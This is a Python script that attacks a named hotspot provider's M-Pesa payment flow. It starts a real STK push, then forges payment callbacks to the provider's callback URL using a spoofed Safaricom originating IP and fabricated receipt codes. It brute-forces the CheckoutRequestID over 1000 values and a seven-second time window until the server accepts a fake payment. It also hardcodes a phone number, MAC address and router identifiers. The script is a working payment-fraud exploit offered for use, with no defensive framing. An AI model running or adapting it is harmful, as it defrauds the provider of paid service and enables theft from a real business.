import uuid
import pprint
import json
import time
from datetime import datetime, timedelta
from zoneinfo import ZoneInfo

import get_id
import txn_code
import lightspeed


EAT = ZoneInfo("Africa/Nairobi")

MAC_ADDRESS = "E4:A7:A0:D7:D6:06"
PHONE_NUMBER = "254101860601"
PHONE_SUFFIX = "101860601"
SITE = "EGERTON"
SITE_PACKAGE_ID = "feaed9b8-2748-4288-a022-9427ed1a3805"
AMOUNT = 500
ROUTER_ID = "f67301ac-3ecc-4071-bbeb-ba2a0b63ba5e"

CALLBACK_URL = "https://connect.lightspeed24x7.com/hotspot/mpesa/callback"
ORIGINATING_IP = "196.201.212.74"
BUSINESS_SHORTCODE = "5461636"

# How many seconds before/after our captured time to probe.
DRIFT_WINDOW_SECONDS = 3
# Small pause between callbacks so responses are attributable.
INTER_REQUEST_DELAY = 0.15


def now_eat():
    return datetime.now(EAT)


def log_timestamp(label, timestamp):
    timestamp = timestamp.astimezone(EAT)
    print(f"\n========== {label} ==========")
    print(f"Date:       {timestamp.strftime('%Y-%m-%d')}")
    print(f"Time:       {timestamp.strftime('%H:%M:%S.%f')}")
    print(f"Timezone:   {timestamp.strftime('%Z (UTC%z)')}")
    print(f"ISO 8601:   {timestamp.isoformat(timespec='microseconds')}")
    print("=" * (len(label) + 22))


def wait_until_next_minute_zero(max_wait=70):
    """Block until the wall clock hits exactly HH:MM:00.000."""
    now = now_eat()
    # Seconds remaining until next :00 boundary (add a hair to land just after)
    seconds_into_minute = now.second + now.microsecond / 1_000_000
    wait = (60 - seconds_into_minute) % 60
    if wait < 1.0:
        wait += 60  # too close — take the next full minute
    if wait > max_wait:
        print(f"Refusing to sleep {wait:.1f}s (max {max_wait}s). Aborting.")
        return False
    print(f"\nWaiting {wait:.2f}s for clock to reach HH:MM:00 ...")
    time.sleep(wait)
    log_timestamp("CLOCK PINNED", now_eat())
    return True


def build_checkout_request_id(component, target_dt):
    """target_dt is already the *candidate* checkout second (tz-aware)."""
    return get_id.generate_checkout_request_id(
        phone_suffix=PHONE_SUFFIX,
        unknown=component,
        date=target_dt.strftime("%d%m%Y"),
        time=target_dt.strftime("%H%M%S"),
    )


def try_callback(candidate_dt, component, transaction_datetime_for_callback):
    """Fire one callback for (candidate second, component). Returns (accepted, response)."""
    checkout_request_id = build_checkout_request_id(component, candidate_dt)

    response = lightspeed.send_mpesa_callback(
        url=CALLBACK_URL,
        originating_ip=ORIGINATING_IP,
        amount=AMOUNT,
        receipt_number=txn_code.generate_mpesa_code(),
        transaction_date=transaction_datetime_for_callback,
        phone_number=int(PHONE_NUMBER),
        checkout_request_id=checkout_request_id,
        merchant_request_id=str(uuid.uuid4()),
        business_shortcode=BUSINESS_SHORTCODE,
        timeout=15,
    )

    try:
        data = json.loads(response.get("response", "{}"))
    except json.JSONDecodeError:
        data = {}

    accepted = data.get("status") != "IGNORED"
    return accepted, response, checkout_request_id


def main():
    print("\nInitiating STK Push ...")

    stk_response = lightspeed.initiate_stk_push(
        mac_address=MAC_ADDRESS,
        phone_number=PHONE_NUMBER,
        site=SITE,
        site_package_id=SITE_PACKAGE_ID,
        amount=AMOUNT,
        router_id=ROUTER_ID,
    )
    stk_response_received_at = now_eat()

    print("\nSTK prompt response:")
    pprint.pprint(stk_response)

    if stk_response.get("status") != "STK_SENT":
        print("\nSTK Prompt returned an unexpected payload.")
        log_timestamp("STK RESPONSE RECEIVED", stk_response_received_at)
        return

    stk_accepted_at = stk_response_received_at
    log_timestamp("STK PROMPT ACCEPTED", stk_accepted_at)

    # Baseline second we *think* M-Pesa used.
    base_dt = get_id.generate_date_time(date_for="checkout")
    # get_id.generate_date_time returns (date_str, time_str) or a string?
    # Normalize to a datetime on EAT.
    if isinstance(base_dt, tuple):
        base_dt = datetime.strptime("".join(base_dt), "%d%m%Y%H%M%S").replace(tzinfo=EAT)
    elif isinstance(base_dt, str):
        base_dt = datetime.strptime(base_dt, "%d%m%Y%H%M%S").replace(tzinfo=EAT)
    # else assume already datetime

    transaction_datetime_for_callback = get_id.generate_date_time(date_for="callback")
    print(f"Baseline checkout second: {base_dt.isoformat()}")
    print(f"Transaction DateTime For Callback: {transaction_datetime_for_callback}")

    # Build candidate seconds: most-likely first, then ±1, ±2, ±3
    offsets = [0]
    for k in range(1, DRIFT_WINDOW_SECONDS + 1):
        offsets.extend([-k, k])
    candidate_seconds = [base_dt + timedelta(seconds=s) for s in offsets]

    components = [f"{i:03d}" for i in range(1000)]

    for cand in candidate_seconds:
        print(f"\n===== Probing second: {cand.strftime('%d%m%Y %H%M%S')} =====")
        for component in components:
            accepted, response, crid = try_callback(
                cand, component, transaction_datetime_for_callback
            )

            if not accepted:
                # stay quiet — 1000x per second floods the console
                time.sleep(INTER_REQUEST_DELAY)
                continue

            callback_accepted_at = now_eat()
            print(f'\nComponent "{component}" accepted ✅')
            print(f"CheckoutRequestID: {crid}")
            log_timestamp("CALLBACK ACCEPTED", callback_accepted_at)

            elapsed = (callback_accepted_at - stk_accepted_at).total_seconds()
            print(f"\nElapsed STK→callback: {elapsed:.6f}s")
            print(f"Resolved second offset from baseline: {(cand - base_dt).total_seconds():+.0f}s")
            print(f"Resolved component: {component}")

            print("\nCallback response:")
            pprint.pprint(response)
            return

        # end components loop
    print("\nNo (second, component) combination was accepted. ❌")


if __name__ == "__main__":
    # Pin to a clean second boundary so drift is integer-seconds only.
    if not wait_until_next_minute_zero():
        raise SystemExit(1)
    main()